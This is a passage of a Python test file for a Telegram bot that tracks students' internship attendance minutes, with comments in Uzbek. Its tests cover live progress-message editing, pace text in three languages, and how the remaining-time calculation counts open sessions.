                "message_id": 1, "ts": 1, "latitude": 1, "longitude": 1, "live_period": 60})).status_code == 403
    finally:
        await _purge(tg)


async def test_live_progress_message_is_edited_not_resent() -> None:
    """Hududga kirganda BITTA xabar; keyin o'zi yangilanadi; sessiya yopilganda yakuniy holat."""
    from aiogram.fsm.context import FSMContext
    from aiogram.fsm.storage.base import StorageKey
    from aiogram.fsm.storage.memory import MemoryStorage

    from app.bot.handlers import practice as h

    class Bot:
        def __init__(self): self.edits = []
        async def edit_message_text(self, text, chat_id, message_id): self.edits.append((message_id, text))

    class Msg:
        def __init__(self, bot):
            self.bot, self.chat, self.sent = bot, type("C", (), {"id": 5})(), []
        async def answer(self, text):
            self.sent.append(text)
            return type("M", (), {"message_id": 100 + len(self.sent)})()

    state = FSMContext(MemoryStorage(), StorageKey(bot_id=1, chat_id=5, user_id=5))
    bot = Bot()
    msg = Msg(bot)

    def body(counted=60, open_min=30, events=()):
        return {"counted_minutes": counted, "required_minutes": 1200, "today_minutes": 60,
                "max_daily_minutes": 240, "company": {"name": "Talaba MChJ"},
                "open_session": {"minutes": open_min, "in_grace": False} if open_min is not None else None,
                "events": [{"type": e} for e in events]}

    await h._sync_live(msg, state, body(events=["entered"]), "uz", edited=False)
    assert len(msg.sent) == 1
    assert "Talaba MChJ" in msg.sent[0] and "1 soat 30 daq" in msg.sent[0]      # 60 + ochiq 30
    # tez-tez keladigan tahrirlar — jim
    await h._sync_live(msg, state, body(open_min=31), "uz", edited=True)
    assert len(msg.sent) == 1 and bot.edits == []
    # throttle o'tgach — YANGI xabar emas, tahrir
    data = await state.get_data()
    await state.update_data(prc_live={**data["prc_live"], "at": 0})
    await h._sync_live(msg, state, body(open_min=40), "uz", edited=True)
    assert len(msg.sent) == 1 and len(bot.edits) == 1 and "1 soat 40 daq" in bot.edits[0][1]
    # sessiya yopildi — yakuniy holat, ochiq qator yo'q, holat tozalandi
    await h._sync_live(msg, state, body(counted=130, open_min=None, events=["session_closed"]), "uz", edited=True)
    assert len(bot.edits) == 2 and "2 soat 10 daq" in bot.edits[1][1]
    assert (await state.get_data()).get("prc_live") is None


def test_menu_pace_text_in_every_language() -> None:
    from app.bot.handlers.practice import _pace_text

    prc = {"recent_days": [{"date": "2030-03-01", "minutes": 0}, {"date": "2030-03-02", "minutes": 90}],
           "remaining_minutes": 600, "days_left": 10, "needed_per_day_minutes": 60,
           "max_daily_minutes": 240, "pace_impossible": False}
    for lang in ("uz", "ru", "en"):
        text = _pace_text(prc, lang)
        assert "02.03" in text and "{" not in text and text.count("\n") >= 3
    hard = {**prc, "needed_per_day_minutes": 300, "pace_impossible": True}
    assert "300" not in _pace_text(hard, "uz") and "5 soat" in _pace_text(hard, "uz")


async def test_remaining_counts_open_session_like_live_message_and_web() -> None:
    """Bot menyusi, jonli xabar va veb bir xil "qolgan" ko'rsatsin: ochiq sessiya ham hisobga olinadi."""
    today = engine.local_date(datetime.now(UTC))
    tg, stir, pid = await _world(starts_on=today - timedelta(days=5), ends_on=today + timedelta(days=5))
    try:
        async with AsyncSessionLocal() as db:
            p = await db.get(StudentPractice, pid)
            now = datetime.now(UTC)
            db.add(PracticeSession(practice_id=pid, local_date=today, started_at=now - timedelta(minutes=45),
                                   last_inside_at=now, raw_minutes=0, credited_minutes=0, flags=[]))
            await db.commit()
            st = await svc.status(db, await db.get(Student, p.student_id))
        prc = st["practice"]
        assert prc["open_session"]["minutes"] >= 44
        assert prc["remaining_minutes"] == prc["required_minutes"] - prc["open_session"]["minutes"]
    finally:
        await _purge(tg, stir)


def test_bot_minutes_drop_zero_parts() -> None:
    from app.bot.handlers.practice import _hm

    assert _hm(47, "uz") == "47 daq" and _hm(240, "uz") == "4 soat" and _hm(80, "uz") == "1 soat 20 daq"
    assert _hm(0, "ru") == "0 мин" and _hm(120, "en") == "2 h"
